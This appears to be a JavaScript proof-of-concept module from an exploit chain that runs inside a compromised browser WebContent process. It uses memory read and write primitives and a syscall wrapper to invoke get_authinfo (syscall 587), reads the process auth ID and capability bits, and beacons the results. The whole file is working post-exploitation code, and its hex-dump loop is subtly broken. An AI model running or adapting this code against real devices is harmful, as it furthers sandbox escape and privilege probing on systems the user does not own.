// probe216 — read WebContent's authid and caps (bit 62 decides budget/APR).
//
// get_authinfo(587): args [self=0, out=0x88-byte authinfo].  The record starts
// with the authid (u64) and the caps top bits (u64).  Bit 62 of caps is the
// gate for budget_*, apr_*, workspace_ctrl.
const p216_SYS_GET_AUTHINFO = 587;

globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;

let p216_buf = 0;

function p216_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p216_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function poc_prepare() {
  p216_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(p216_buf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  return [{ rax: p216_SYS_GET_AUTHINFO, address: T.syscall_wrapper, args: [0, p216_buf], tag: 'get_authinfo' }];
}

function poc_done() {
  return true;
}

function poc_finish() {
  const authid = p216_u64(p216_buf);
  const caps = p216_u64(p216_buf + 8);
  const cap62 = (caps >> 62n) & 1n;
  let hex = '';
  for (let i = 0; i < 0x20; i++) hex += ('00' + p216_u32(p216_buf + i).toString(16)).slice(-2);
  beacon('P216', `authid=0x${authid.toString(16)}|caps=0x${caps.toString(16)}|cap62=${cap62}|rec=${hex}`);
}
